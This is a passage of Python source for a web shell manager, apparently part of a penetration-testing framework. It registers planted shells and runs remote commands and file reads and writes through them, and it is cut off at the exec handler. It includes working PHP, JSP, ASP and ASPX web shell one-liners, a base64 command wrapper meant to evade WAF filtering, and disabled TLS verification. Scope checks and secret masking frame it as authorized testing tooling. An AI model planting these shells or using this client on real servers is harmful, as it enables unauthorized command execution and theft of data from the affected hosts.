"""Controlled WebShell manager (brokered add / list / exec / file / remove).

Design rules enforced here:

* **Scope is checked twice.** ``webshell_add`` requires the registered URL to be
  inside the *effective* :class:`ScopePolicy`, and every later ``exec``/``file``
  action re-validates the *stored* URL host before a single byte is transmitted.
* **Secrets stay in the state store, never in tool output.** The WebShell password
  and secret header values are persisted verbatim (they are needed for transport)
  but every read path (:func:`list_webshells`, handler payloads) returns them
  masked and every error/output string is scrubbed through :func:`_redact_text`.
* **No automatic credential testing.** ``run_webshell_add`` only inserts the row;
  it never contacts the shell.  Detonating a shell is a separately scoped action.
* **Cleanup is always allowed.** ``run_webshell_remove`` is SQLite-only and never
  consults the network scope, so operators can purge footholds even after a scope
  has been narrowed.
* **No redirects, bounded bodies.** The default transport (``http_send``) uses
  ``urllib`` with environment proxy support, refuses 3xx redirects and reads at
  most :data:`MAX_RESPONSE_BYTES` per response.
* **Injectable transport.** ``sender(method, url, headers, data, timeout) ->
  (status_code, text)`` can be supplied by tests/brokers so no network is hit.

All handlers follow the repository ``(exit_code, stdout, stderr)`` convention:
stdout is always a JSON object carrying an ``ok`` boolean, stderr carries the
human-readable error, and a scope denial is reported as exit code ``126`` with a
``scope_denied`` marker in both streams.
"""

from __future__ import annotations

import base64
from collections.abc import Callable, Mapping
import json
import re
import shlex
import ssl
from typing import Any
import urllib.error
import urllib.parse
import urllib.request

from xterfusion.control.scope import ScopeEnforcer
from xterfusion.models import ActionProposal, ScopePolicy, new_id, utc_now_iso
from xterfusion.storage.db import StateStore


# ---------------------------------------------------------------------------
# Public surface / capability constants
# ---------------------------------------------------------------------------

WEBSHELL_TOOL_NAMES = frozenset(
    {
        "webshell_add",
        "webshell_list",
        "webshell_exec",
        "webshell_file",
        "webshell_remove",
    }
)

SHELL_TYPES = frozenset({"php", "jsp", "asp", "aspx"})

DEFAULT_CMD_PARAMS: dict[str, str] = {
    "php": "cmd",
    "jsp": "cmd",
    "asp": "cmd",
    "aspx": "cmd",
}

#: Minimal server-side payload shapes understood by the managed transport.  The
#: transport itself only needs ``<cmd_param>`` to arrive as a request parameter;
#: these snippets document/emit the matching one-liner an operator can plant.
SHELL_CODE_TEMPLATES: dict[str, str] = {
    "php": "<?php system($_POST['{param}']); ?>",
    "jsp": "<% Runtime.getRuntime().exec(request.getParameter(\"{param}\")); %>",
    "asp": "<% CreateObject(\"WScript.Shell\").Exec(Request.Form(\"{param}\")).StdOut.ReadAll() %>",
    "aspx": (
        "<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start("
        "\"cmd.exe\", \"/c \" + Request[\"{param}\"]); %>"
    ),
}

#: Request-parameter names that control WebShellClient and are therefore never
#: forwarded to the remote shell as ordinary extra parameters.
_RESERVED_EXTRA_KEYS = frozenset(
    {
        "password_param",
        "auth",
        "username",
        "base64",
        "encode",
        "max_bytes",
        "timeout_sec",
    }
)

MAX_RESPONSE_BYTES = 512 * 1024          # hard per-response transport cap
MAX_COMMAND_CHARS = 8 * 1024            # per-command cap
MAX_FILE_WRITE_BYTES = 256 * 1024       # per file_write content cap (raw bytes)
MAX_PATH_CHARS = 4096
MAX_SECRET_CHARS = 2048
MAX_MAPPING_KEYS = 64
MAX_MAPPING_VALUE_CHARS = 8192
MAX_LIST_ROWS = 1000
DEFAULT_TIMEOUT_SEC = 10.0
MAX_TIMEOUT_SEC = 120.0

DEFAULT_USER_AGENT = "XterFusion-WebShell/1.0"
WRITE_OK_MARKER = "__XF_WS_WRITE_OK__"
TRUNCATION_MARKER = "\n...[truncated]"

_PARAM_NAME_RE = re.compile(r"^[A-Za-z0-9_\[\]\.\-]{1,64}$")

_SENSITIVE_KEY_RE = re.compile(
    r"(?i)(passwd|password|passphrase|secret|token|api[_-]?key|apikey|"
    r"access[_-]?key|private[_-]?key|authorization|cookie|session|sess|csrf|"
    r"credential|bearer|pwd|pass$)"
)
_SECRET_KV_RE = re.compile(
    r"(?i)((?:password|passwd|pwd|secret|token|api[_-]?key|apikey|"
    r"access[_-]?key|private[_-]?key|authorization|cookie|session(?:id)?)"
    r"\s*[=:]\s*)(\"[^\"]*\"|'[^']*'|[^\s&;,\"']+)"
)
_BEARER_RE = re.compile(r"(?i)(\b(?:bearer|basic|token)\s+)([A-Za-z0-9._~+/=\-]{4,})")
_URL_USERINFO_RE = re.compile(r"(://[^/\s:@]+:)([^@\s/]+)(@)")


# ---------------------------------------------------------------------------
# Schema
# ---------------------------------------------------------------------------

_WEBSHELL_TABLE_SQL = """
CREATE TABLE IF NOT EXISTS webshells (
    shell_id TEXT PRIMARY KEY,
    task_id TEXT,
    url TEXT,
    shell_type TEXT,
    method TEXT DEFAULT 'post',
    cmd_param TEXT DEFAULT 'cmd',
    password TEXT DEFAULT '',
    extra_params_json TEXT DEFAULT '{}',
    headers_json TEXT DEFAULT '{}',
    status TEXT DEFAULT 'active',
    os_info TEXT DEFAULT '',
    last_used_at TEXT DEFAULT '',
    created_by TEXT DEFAULT '',
    created_at TEXT,
    updated_at TEXT
)
""".strip()

_WEBSHELL_INDEX_SQL = (
    "CREATE INDEX IF NOT EXISTS idx_webshells_task ON webshells(task_id)"
)



def ensure_webshell_schema(store: StateStore) -> None:
    """Create the ``webshells`` table + task index if missing (idempotent)."""
    store.execute(_WEBSHELL_TABLE_SQL)
    store.execute(_WEBSHELL_INDEX_SQL)


# ---------------------------------------------------------------------------
# Secret handling / masking / redaction
# ---------------------------------------------------------------------------


def mask_secret(value: Any) -> str:
    """Return a display-safe representation of a secret (never the raw value)."""
    raw = "" if value is None else str(value)
    if not raw:
        return ""
    if len(raw) >= 8:
        return "__masked__:" + raw[-4:]
    return "***"


def _is_sensitive_key(key: Any) -> bool:
    return bool(_SENSITIVE_KEY_RE.search(str(key or "")))


def _parse_json_dict(value: Any) -> dict[str, Any]:
    """Coerce a JSON column / mapping into a plain ``dict`` (never raises)."""
    if isinstance(value, Mapping):
        return {str(k): v for k, v in value.items()}
    if isinstance(value, (str, bytes, bytearray)):
        try:
            decoded = json.loads(value)
        except (TypeError, ValueError):
            return {}
        if isinstance(decoded, dict):
            return {str(k): v for k, v in decoded.items()}
    return {}


def _shell_headers(shell: Mapping[str, Any]) -> dict[str, Any]:
    if "headers_json" in shell:
        return _parse_json_dict(shell.get("headers_json"))
    return _parse_json_dict(shell.get("headers"))


def _shell_extra(shell: Mapping[str, Any]) -> dict[str, Any]:
    if "extra_params_json" in shell:
        return _parse_json_dict(shell.get("extra_params_json"))
    return _parse_json_dict(shell.get("extra_params"))


def _redact_headers(headers: Mapping[str, Any]) -> dict[str, str]:
    redacted: dict[str, str] = {}
    for key, value in headers.items():
        text = "" if value is None else str(value)
        if _is_sensitive_key(key):
            redacted[str(key)] = mask_secret(text)
        else:
            redacted[str(key)] = text[:512]
    return redacted


def _redact_extra(extra: Mapping[str, Any]) -> dict[str, str]:
    redacted: dict[str, str] = {}
    for key, value in extra.items():
        text = "" if value is None else str(value)
        if _is_sensitive_key(key):
            redacted[str(key)] = mask_secret(text)
        else:
            redacted[str(key)] = text[:512]
    return redacted


def _redact_url(url: Any) -> str:
    """Mask userinfo passwords and secret-looking query values in a URL."""
    raw = str(url or "")
    if not raw:
        return ""
    try:
        parts = urllib.parse.urlsplit(raw)
    except ValueError:
        return _URL_USERINFO_RE.sub(r"\1***\3", raw)
    netloc = parts.netloc
    if "@" in netloc:
        userinfo, _, hostport = netloc.rpartition("@")
        if ":" in userinfo:
            user = userinfo.split(":", 1)[0]
            userinfo = f"{user}:***"
        else:
            userinfo = "***"
        netloc = f"{userinfo}@{hostport}"
    query = parts.query
    if query:
        pairs = urllib.parse.parse_qsl(query, keep_blank_values=True)
        if pairs:
            query = urllib.parse.urlencode(
                [(k, "***" if _is_sensitive_key(k) else v) for k, v in pairs]
            )
    fragment = parts.fragment
    if fragment and _is_sensitive_key(fragment.split("=", 1)[0]):
        fragment = "***"
    return urllib.parse.urlunsplit(
        (parts.scheme, netloc, parts.path, query, fragment)
    )


def _redact_text(text: Any, secrets: Any = None) -> str:
    """Scrub known secret literals and password-shaped key/value pairs from text."""
    out = str(text or "")
    if not out:
        return out
    for secret in secrets or []:
        literal = "" if secret is None else str(secret)
        if len(literal) >= 3 and literal in out:
            out = out.replace(literal, "***")
    out = _URL_USERINFO_RE.sub(r"\1***\3", out)
    out = _SECRET_KV_RE.sub(r"\1***", out)
    out = _BEARER_RE.sub(r"\1***", out)
    return out


def _shell_secrets(shell: Mapping[str, Any]) -> list[str]:
    """Collect every plaintext secret that must be scrubbed from messages."""
    secrets: list[str] = []
    password = str(shell.get("password") or "")
    if password:
        secrets.append(password)
    for key, value in _shell_headers(shell).items():
        if _is_sensitive_key(key) and value not in (None, ""):
            secrets.append(str(value))
    for key, value in _shell_extra(shell).items():
        if _is_sensitive_key(key) and value not in (None, ""):
            secrets.append(str(value))
    url = str(shell.get("url") or "")
    if url:
        try:
            parts = urllib.parse.urlsplit(url)
            if parts.password:
                secrets.append(parts.password)
            for key, value in urllib.parse.parse_qsl(
                parts.query, keep_blank_values=True
            ):
                if _is_sensitive_key(key) and value:
                    secrets.append(value)
        except ValueError:
            pass
    # De-duplicate while preserving order.
    return list(dict.fromkeys(secret for secret in secrets if secret))


# ---------------------------------------------------------------------------
# Small coercion helpers
# ---------------------------------------------------------------------------


def _truthy(value: Any) -> bool:
    if isinstance(value, bool):
        return value
    if value is None:
        return False
    if isinstance(value, (int, float)):
        return value != 0
    return str(value).strip().lower() in ("1", "true", "yes", "on", "y")


def _coerce_mapping(value: Any) -> dict[str, str]:
    if not isinstance(value, Mapping):
        return {}
    out: dict[str, str] = {}
    for key, raw in list(value.items())[:MAX_MAPPING_KEYS]:
        name = str(key).strip()
        if not name or len(name) > 128:
            continue
        if isinstance(raw, (dict, list, tuple)):
            text = json.dumps(raw, ensure_ascii=False)
        elif raw is None:
            text = ""
        else:
            text = str(raw)
        out[name] = text[:MAX_MAPPING_VALUE_CHARS]
    return out


def _normalize_url(value: Any) -> str:
    text = str(value or "").strip()
    if text and "://" not in text:
        text = "http://" + text
    return text


def _validate_remote_path(path: Any) -> str:
    text = str(path or "")
    if not text.strip():
        raise WebShellError("invalid_path: 'path' is required.")
    if len(text) > MAX_PATH_CHARS:
        raise WebShellError("invalid_path: 'path' is too long.")
    if any(ord(ch) < 32 for ch in text):
        raise WebShellError("invalid_path: control characters are not allowed.")
    return text


def _coerce_timeout(proposal: ActionProposal, params: Mapping[str, Any]) -> float:
    raw_sp = params.get("timeout_sec")
    if raw_sp is not None:
        try:
            return max(1.0, min(MAX_TIMEOUT_SEC, float(raw_sp)))
        except (TypeError, ValueError):
            pass
    try:
        return max(1.0, min(MAX_TIMEOUT_SEC, float(proposal.timeout_sec)))
    except (TypeError, ValueError):
        return DEFAULT_TIMEOUT_SEC


# ---------------------------------------------------------------------------
# Scope helpers
# ---------------------------------------------------------------------------


def _effective_scope(
    proposal: ActionProposal, effective_scope: ScopePolicy | None
) -> ScopePolicy | None:
    if effective_scope is not None:
        return effective_scope
    return getattr(proposal, "scope_policy", None)


def _scope_allows(scope: ScopePolicy | None, url: str) -> tuple[bool, str]:
    if scope is None:
        return False, "no effective ScopePolicy is available (fail-closed)."
    try:
        result = ScopeEnforcer.check_target(scope, url)
    except Exception as exc:  # malformed URL must never crash the handler
        return False, f"unparseable target URL ({exc})."
    return bool(result.allowed), str(result.reason or "")


# ---------------------------------------------------------------------------
# HTTP transport
# ---------------------------------------------------------------------------


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Refuse redirects: a 3xx is surfaced as an HTTPError instead of followed."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D102
        return None


_OPENER: urllib.request.OpenerDirector | None = None


def _default_opener() -> urllib.request.OpenerDirector:
    global _OPENER
    if _OPENER is None:
        # WebShells are frequently served from lab hosts with self-signed or
        # mismatched certificates; verification is disabled for this bounded,
        # explicitly in-scope transport (mirrors the intranet probe tooling).
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        _OPENER = urllib.request.build_opener(
            _NoRedirectHandler(),
            urllib.request.ProxyHandler(urllib.request.getproxies()),
            urllib.request.HTTPSHandler(context=context),
        )
    return _OPENER


def _decode_capped(raw: bytes) -> str:
    text = raw[:MAX_RESPONSE_BYTES].decode("utf-8", errors="replace")
    if len(raw) > MAX_RESPONSE_BYTES:
        text += TRUNCATION_MARKER
    return text


def http_send(
    method: str,
    url: str,
    headers: Mapping[str, Any] | None,
    data: bytes | str | None,
    timeout: float,
) -> tuple[int, str]:
    """Default transport: urllib + env proxies, no redirects, <=512 KiB body.

    Returns ``(status_code, text)``.  HTTP error statuses are returned like any
    other response; connection/TLS failures raise to the caller.
    """
    verb = str(method or "GET").strip().upper()
    request_headers = {str(k): str(v) for k, v in (headers or {}).items()}
    body = data.encode("utf-8") if isinstance(data, str) else data
    if body is not None and not any(
        key.lower() == "content-type" for key in request_headers
    ):
        request_headers["Content-Type"] = "application/x-www-form-urlencoded"
    request_headers.setdefault("User-Agent", DEFAULT_USER_AGENT)
    try:
        seconds = max(0.5, min(MAX_TIMEOUT_SEC, float(timeout)))
    except (TypeError, ValueError):
        seconds = DEFAULT_TIMEOUT_SEC
    try:
        request = urllib.request.Request(
            url=url, data=body, headers=request_headers, method=verb
        )
        opener = _default_opener()
        response = opener.open(request, timeout=seconds)
    except urllib.error.HTTPError as exc:
        try:
            raw = exc.read(MAX_RESPONSE_BYTES + 1)
        finally:
            exc.close()
        return int(exc.code), _decode_capped(raw)
    except Exception as exc:
        # Contract: transport failures are reported as status 0 + redacted text,
        # never raised at the caller and never echoing URL credentials.
        return 0, _redact_text(
            f"transport_error: {type(exc).__name__}: {exc}", []
        )
    try:
        raw = response.read(MAX_RESPONSE_BYTES + 1)
        return int(response.status), _decode_capped(raw)
    finally:
        response.close()


Sender = Callable[
    [str, str, dict[str, str], bytes | None, float], tuple[int, str]
]


class WebShellError(RuntimeError):
    """Transport / remote-shell failure with an optional HTTP status code."""

    def __init__(self, message: str, status_code: int = 0) -> None:
        super().__init__(message)
        self.status_code = int(status_code or 0)


class WebShellClient:
    """Bounded command/file transport for one registered WebShell row.

    Parameters
    ----------
    shell:
        A ``webshells`` row (or compatible mapping).  ``headers_json`` /
        ``extra_params_json`` are accepted as JSON strings; ``headers`` /
        ``extra_params`` as mappings (test convenience).
    sender:
        Injectable transport with the :func:`http_send` signature.
    use_base64:
        Wrap commands in a portable base64 decode preamble so payloads survive
        WAF/keyword filtering (``sh`` on Unix, PowerShell ``-EncodedCommand`` on
        Windows).
    max_bytes:
        Response cap applied even to injected senders.
    """

    def __init__(
        self,
        shell: Mapping[str, Any],
        *,
        sender: Sender | None = None,
        timeout: float = DEFAULT_TIMEOUT_SEC,
        use_base64: bool = False,
        max_bytes: int = MAX_RESPONSE_BYTES,
    ) -> None:
        self.shell: dict[str, Any] = dict(shell)
        self._url = str(self.shell.get("url") or "").strip()
        if not self._url:
            raise WebShellError("invalid_shell: registered WebShell has no URL.")
        shell_type = str(self.shell.get("shell_type") or "php").strip().lower()
        self.shell_type = shell_type if shell_type in SHELL_TYPES else "php"
        method = str(self.shell.get("method") or "post").strip().lower()
        self._method = method if method in ("get", "post") else "post"
        self._cmd_param = (
            str(self.shell.get("cmd_param") or "").strip()
            or DEFAULT_CMD_PARAMS[self.shell_type]
        )
        self._password = str(self.shell.get("password") or "")
        self._headers = {
            str(k): str(v)
            for k, v in _shell_headers(self.shell).items()
            if v is not None
        }
        self._extra_params = {
            str(k): v for k, v in _shell_extra(self.shell).items()
        }
        self._sender: Sender = sender if sender is not None else http_send
        try:
            self._timeout = max(1.0, min(MAX_TIMEOUT_SEC, float(timeout)))
        except (TypeError, ValueError):
            self._timeout = DEFAULT_TIMEOUT_SEC
        try:
            self._max_bytes = max(4096, min(int(max_bytes), MAX_RESPONSE_BYTES))
        except (TypeError, ValueError):
            self._max_bytes = MAX_RESPONSE_BYTES
        self.use_base64 = bool(
            use_base64
            or _truthy(self._extra_params.get("base64"))
            or _truthy(self._extra_params.get("encode"))
        )

        # Per-call observations (reset by each public operation).
        self.last_status_code = 0
        self.last_truncated = False
        self.last_write_confirmed = False

    # -- public operations ---------------------------------------------------

    def execute(self, cmd: str) -> str:
        """Run a shell command and return the raw (capped) response text."""
        command = str(cmd or "")
        if not command.strip():
            raise WebShellError("empty_command: command is required.")
        if len(command) > MAX_COMMAND_CHARS:
            raise WebShellError(
                f"command_too_large: command exceeds {MAX_COMMAND_CHARS} characters."
            )
        return self._deliver(self._wrap_command(command), require_text=True)

    def file_list(self, path: str) -> str:
        """List a remote directory; returns raw ``ls``/``dir`` output."""
        target = _validate_remote_path(path)
        if self._is_windows():
            if '"' in target:
                raise WebShellError("invalid_path: double quotes are not allowed.")
            command = f'dir /a "{target}"'
        else:
            command = f"ls -la {shlex.quote(target)}"
        return self._deliver(self._wrap_command(command), require_text=True)

    def file_read(self, path: str) -> str:
        """Read a remote text file; returns raw (capped) file content."""
        target = _validate_remote_path(path)
        if self._is_windows():
            if '"' in target:
                raise WebShellError("invalid_path: double quotes are not allowed.")
            command = f'type "{target}"'
        else:
            command = f"cat {shlex.quote(target)}"
        return self._deliver(self._wrap_command(command), require_text=False)

    def file_write(self, path: str, content: str) -> str:
        """Write text content to a remote path; returns the raw response text."""
        target = _validate_remote_path(path)
        if isinstance(content, bytes):
            raw = content
        else:
            raw = str(content if content is not None else "").encode("utf-8")
        if len(raw) > MAX_FILE_WRITE_BYTES:
            raise WebShellError(
                f"content_too_large: write content exceeds {MAX_FILE_WRITE_BYTES} bytes."
            )
        encoded = base64.b64encode(raw).decode("ascii")
        if self._is_windows():
            safe_path = target.replace("'", "''")
            command = (
                "powershell -NoProfile -NonInteractive -Command "
                f"\"[IO.File]::WriteAllBytes('{safe_path}',"
                f"[Convert]::FromBase64String('{encoded}'));"
                f"Write-Output '{WRITE_OK_MARKER}'\""
            )
        else:
            command = (
                f"printf %s {encoded} | base64 -d > {shlex.quote(target)}"
                f" && printf %s {WRITE_OK_MARKER}"
            )
        text = self._deliver(self._wrap_command(command), require_text=False)
        self.last_write_confirmed = WRITE_OK_MARKER in text
        return text

    # -- internals -----------------------------------------------------------

    def _is_windows(self) -> bool:
        os_info = str(self.shell.get("os_info") or "").lower()
        extra_os = str(
            self._extra_params.get("os") or self._extra_params.get("os_info") or ""
        ).lower()
        marker = f"{os_info} {extra_os}"
        return any(token in marker for token in ("win", "windows", "iis", "microsoft"))

    def _registry_secrets(self) -> list[str]:
        secrets = [self._password] if self._password else []
        for key, value in self._headers.items():
            if _is_sensitive_key(key) and value:
                secrets.append(value)
        return [secret for secret in secrets if secret]

    def _wrap_command(self, command: str) -> str:
        if not self.use_base64:
            return command
        if self._is_windows():
            encoded = base64.b64encode(command.encode("utf-16-le")).decode("ascii")
            return (
                "powershell -NoProfile -NonInteractive -EncodedCommand " + encoded
            )
        encoded = base64.b64encode(command.encode("utf-8")).decode("ascii")
        return f"printf %s {encoded} | base64 -d | sh"

    def _wire_params(self, payload: str, headers: dict[str, str]) -> dict[str, str]:
        wire: dict[str, str] = {}
        for key, value in self._extra_params.items():
            name = str(key)
            if not name or name in _RESERVED_EXTRA_KEYS or name.startswith("_"):
                continue
            wire[name] = "" if value is None else str(value)
        wire[self._cmd_param] = payload
        auth = str(self._extra_params.get("auth") or "").strip().lower()
        if self._password:
            if auth == "basic":
                username = str(self._extra_params.get("username") or "")
                token = base64.b64encode(
                    f"{username}:{self._password}".encode("utf-8")
                ).decode("ascii")
                headers["Authorization"] = f"Basic {token}"
            else:
                param_name = (
                    str(self._extra_params.get("password_param") or "").strip()
                    or "password"
                )
                wire.setdefault(param_name, self._password)
        return wire

    def _request(
        self,
        method: str,
        url: str,
        headers: dict[str, str],
        data: bytes | None,
    ) -> tuple[int, str]:
        try:
            result = self._sender(method, url, headers, data, self._timeout)
        except Exception as exc:
            raise WebShellError(
                f"transport_error: {type(exc).__name__}: {exc}"
            ) from exc
        try:
            status, text = result
            status_code = int(status)
            body = text if isinstance(text, str) else str(text or "")
        except (TypeError, ValueError) as exc:
            raise WebShellError(
                "transport_error: sender did not return a (status, text) tuple."
            ) from exc
        if len(body) > self._max_bytes:
            body = body[: self._max_bytes] + TRUNCATION_MARKER
            self.last_truncated = True
        return status_code, body

    def _deliver(self, payload: str, *, require_text: bool) -> str:
        self.last_status_code = 0
        self.last_truncated = False
        self.last_write_confirmed = False
        headers = dict(self._headers)
        wire = self._wire_params(payload, headers)
        headers.setdefault("Accept", "*/*")
        if self._method == "get":
            url = self._url
            if wire:
                url += ("&" if "?" in url else "?") + urllib.parse.urlencode(wire)
            data: bytes | None = None
            verb = "GET"
        else:
            url = self._url
            data = urllib.parse.urlencode(wire).encode("utf-8")
            headers.setdefault(
                "Content-Type", "application/x-www-form-urlencoded"
            )
            verb = "POST"
        status, text = self._request(verb, url, headers, data)
        self.last_status_code = status
        preview = _redact_text(text[:200], self._registry_secrets())
        if status != 200:
            raise WebShellError(
                f"http_status_{status}: {preview}".strip(), status
            )
        if require_text and not text.strip():
            raise WebShellError(
                "empty_response: remote shell returned HTTP 200 without output.",
                status,
            )
        return text


# ---------------------------------------------------------------------------
# Read-only registry listing (always masked)
# ---------------------------------------------------------------------------


def _public_shell(row: Mapping[str, Any]) -> dict[str, Any]:
    extra = _shell_extra(row)
    headers = _shell_headers(row)
    password = str(row.get("password") or "")
    return {
        "shell_id": str(row.get("shell_id") or ""),
        "task_id": str(row.get("task_id") or ""),
        "url": _redact_url(row.get("url")),
        "shell_type": str(row.get("shell_type") or ""),
        "method": str(row.get("method") or ""),
        "cmd_param": str(row.get("cmd_param") or ""),
        "password": mask_secret(password),
        "has_password": bool(password),
        "extra_params": _redact_extra(extra),
        "headers": _redact_headers(headers),
        "status": str(row.get("status") or ""),
        "os_info": str(row.get("os_info") or ""),
        "last_used_at": str(row.get("last_used_at") or ""),
        "created_by": str(row.get("created_by") or ""),
        "created_at": str(row.get("created_at") or ""),
        "updated_at": str(row.get("updated_at") or ""),
    }


def list_webshells(store: StateStore, task_id: str = "") -> list[dict[str, Any]]:
    """Return masked WebShell registry rows (all tasks when ``task_id`` empty)."""
    ensure_webshell_schema(store)
    if task_id:
        rows = store.fetchall(
            "SELECT * FROM webshells WHERE task_id = ? "
            "ORDER BY created_at DESC, shell_id ASC LIMIT ?",
            (str(task_id), MAX_LIST_ROWS),
        )
    else:
        rows = store.fetchall(
            "SELECT * FROM webshells ORDER BY created_at DESC, shell_id ASC LIMIT ?",
            (MAX_LIST_ROWS,),
        )
    return [_public_shell(row) for row in rows]


# ---------------------------------------------------------------------------
# Handler plumbing
# ---------------------------------------------------------------------------


def _ok(payload: dict[str, Any]) -> tuple[int, str, str]:
    payload = {"ok": True, **payload}
    return 0, json.dumps(payload, ensure_ascii=False, sort_keys=True), ""


def _error(code: int, message: str, **extra: Any) -> tuple[int, str, str]:
    payload: dict[str, Any] = {"ok": False, "error": message}
    payload.update(extra)
    return code, json.dumps(payload, ensure_ascii=False, sort_keys=True), message


def _scope_denied(reason: str) -> tuple[int, str, str]:
    message = f"scope_denied: {reason}"
    payload = {"ok": False, "error": message, "scope_denied": True}
    return 126, json.dumps(payload, ensure_ascii=False, sort_keys=True), message


def _task_denied(reason: str) -> tuple[int, str, str]:
    message = f"task_mismatch: {reason}"
    payload = {"ok": False, "error": message, "task_mismatch": True}
    return 126, json.dumps(payload, ensure_ascii=False, sort_keys=True), message


def _store_required(store: Any) -> tuple[int, str, str] | None:
    if store is None:
        return _error(1, "state_store_required: WebShell tools need the task StateStore.")
    return None


def _load_shell_row(store: StateStore, shell_id: str) -> dict[str, Any] | None:
    ensure_webshell_schema(store)
    return store.fetchone(
        "SELECT * FROM webshells WHERE shell_id = ?", (str(shell_id),)
    )


def _guard_shell(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
    params: Mapping[str, Any],
    tool_name: str,
) -> tuple[dict[str, Any] | None, tuple[int, str, str] | None]:
    """Load a shell row, enforce task ownership and re-check the stored URL scope."""
    shell_id = str(params.get("shell_id") or "").strip()
    if not shell_id:
        return None, _error(2, f"{tool_name} requires 'shell_id'.")
    try:
        row = _load_shell_row(store, shell_id)
    except Exception as exc:
        return None, _error(1, f"db_error: {type(exc).__name__}")
    if row is None:
        return None, _error(2, f"webshell_not_found: {shell_id}")
    if not _truthy(params.get("allow_cross_task")) and str(
        row.get("task_id") or ""
    ) != str(proposal.task_id or ""):
        return None, _task_denied(
            "stored WebShell belongs to a different task; pass "
            "allow_cross_task=true only for authorized cross-task cleanup."
        )
    scope = _effective_scope(proposal, effective_scope)
    allowed, reason = _scope_allows(scope, str(row.get("url") or ""))
    if not allowed:
        return None, _scope_denied(_redact_text(reason, _shell_secrets(row)))
    return row, None


def _touch_shell(store: StateStore, shell_id: str) -> str:
    timestamp = utc_now_iso()
    with store.transaction() as conn:
        conn.execute(
            "UPDATE webshells SET last_used_at = ?, updated_at = ? WHERE shell_id = ?",
            (timestamp, timestamp, str(shell_id)),
        )
    return timestamp


def _build_client(
    row: Mapping[str, Any],
    proposal: ActionProposal,
    params: Mapping[str, Any],
    sender: Sender | None,
) -> WebShellClient:
    """Build a WebShellClient for a row, deriving base64/timeout options."""
    return WebShellClient(
        row,
        sender=sender,
        timeout=_coerce_timeout(proposal, params),
        use_base64=_truthy(params.get("base64")) or _truthy(params.get("encode")),
    )


def _client_error(exc: Exception, secrets: list[str]) -> tuple[int, str, str]:
    message = _redact_text(str(exc), secrets) or f"{type(exc).__name__}"
    return _error(1, message)


# ---------------------------------------------------------------------------
# Tool handlers
# ---------------------------------------------------------------------------


def run_webshell_add(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
    sender: Sender | None = None,
) -> tuple[int, str, str]:
    """Register an in-scope WebShell (no credential test, no network I/O)."""
    missing = _store_required(store)
    if missing is not None:
        return missing
    params = dict(proposal.params or {})
    raw_url = str(params.get("url") or "").strip()
    if not raw_url:
        return _error(2, "webshell_add requires 'url'.")
    url = _normalize_url(raw_url)
    try:
        parsed = urllib.parse.urlsplit(url)
        parsed.port  # raises ValueError on a malformed port
    except ValueError:
        return _error(2, "invalid_url: URL cannot be parsed.")
    if parsed.scheme not in ("http", "https"):
        return _error(2, "invalid_url: only http/https WebShell URLs are supported.")
    if not parsed.hostname:
        return _error(2, "invalid_url: URL host is missing.")

    shell_type = str(params.get("shell_type") or "php").strip().lower()
    if shell_type not in SHELL_TYPES:
        return _error(
            2,
            "unsupported_shell_type: expected one of "
            + ", ".join(sorted(SHELL_TYPES)),
        )
    method = str(params.get("method") or "post").strip().lower()
    if method not in ("get", "post"):
        return _error(2, "invalid_method: method must be 'get' or 'post'.")
    cmd_param = str(params.get("cmd_param") or DEFAULT_CMD_PARAMS[shell_type]).strip()
    if not _PARAM_NAME_RE.match(cmd_param):
        return _error(
            2,
            "invalid_cmd_param: use 1-64 chars from [A-Za-z0-9_.[]-] "
            "(array params like cmd[] are allowed).",
        )
    password_raw = params.get("password")
    if password_raw in (None, ""):
        password_raw = params.get("pass")
    password = "" if password_raw is None else str(password_raw)
    if len(password) > MAX_SECRET_CHARS:
        return _error(2, "secret_too_large: password exceeds the stored secret limit.")
    headers = _coerce_mapping(params.get("headers"))
    extra_params = _coerce_mapping(params.get("extra_params"))
    os_info = str(params.get("os_info") or "")[:200]

    scope = _effective_scope(proposal, effective_scope)
    allowed, reason = _scope_allows(scope, url)
    if not allowed:
        secrets = [password] if password else []
        secrets.extend(
            str(value)
            for key, value in headers.items()
            if _is_sensitive_key(key) and value not in (None, "")
        )
        try:
            userinfo_password = parsed.password
        except ValueError:
            userinfo_password = None
        if userinfo_password:
            secrets.append(userinfo_password)
        return _scope_denied(_redact_text(reason, secrets))

    shell_id = new_id("ws")
    now = utc_now_iso()
    try:
        ensure_webshell_schema(store)
        with store.transaction() as conn:
            conn.execute(
                """
                INSERT INTO webshells
                (shell_id, task_id, url, shell_type, method, cmd_param, password,
                 extra_params_json, headers_json, status, os_info, last_used_at,
                 created_by, created_at, updated_at)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 'active', ?, '', ?, ?, ?)
                """,
                (
                    shell_id,
                    str(proposal.task_id or ""),
                    url,
                    shell_type,
                    method,
                    cmd_param,
                    password,
                    json.dumps(extra_params, ensure_ascii=False, sort_keys=True),
                    json.dumps(headers, ensure_ascii=False, sort_keys=True),
                    os_info,
                    str(proposal.worker_id or ""),
                    now,
                    now,
                ),
            )
    except Exception as exc:
        return _error(
            1,
            _redact_text(
                f"db_error: {type(exc).__name__}: {exc}",
                [password] if password else [],
            ),
        )

    # Deliberately no probe: credential verification is a separate scoped action.
    return _ok(
        {
            "shell_id": shell_id,
            "task_id": str(proposal.task_id or ""),
            "url": _redact_url(url),
            "shell_type": shell_type,
            "method": method,
            "cmd_param": cmd_param,
            "status": "active",
            "password": mask_secret(password),
            "has_password": bool(password),
            "created_at": now,
            "scope_checked": True,
            "credential_test": False,
        }
    )


def run_webshell_list(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
    sender: Sender | None = None,
) -> tuple[int, str, str]:
    """List registered WebShells with passwords/headers masked."""
    missing = _store_required(store)
    if missing is not None:
        return missing
    params = dict(proposal.params or {})
    show_all = _truthy(params.get("all"))
    task_id = "" if show_all else str(proposal.task_id or "")
    try:
        rows = list_webshells(store, task_id=task_id)
    except Exception as exc:
        return _error(1, f"db_error: {type(exc).__name__}")
    return _ok(
        {
            "webshells": rows,
            "count": len(rows),
            "all_tasks": show_all,
            "secrets_masked": True,
        }
    )


def run_webshell_exec(
    proposal: ActionProposal,
    effective_scope: ScopePolicy | None,
    store: StateStore,
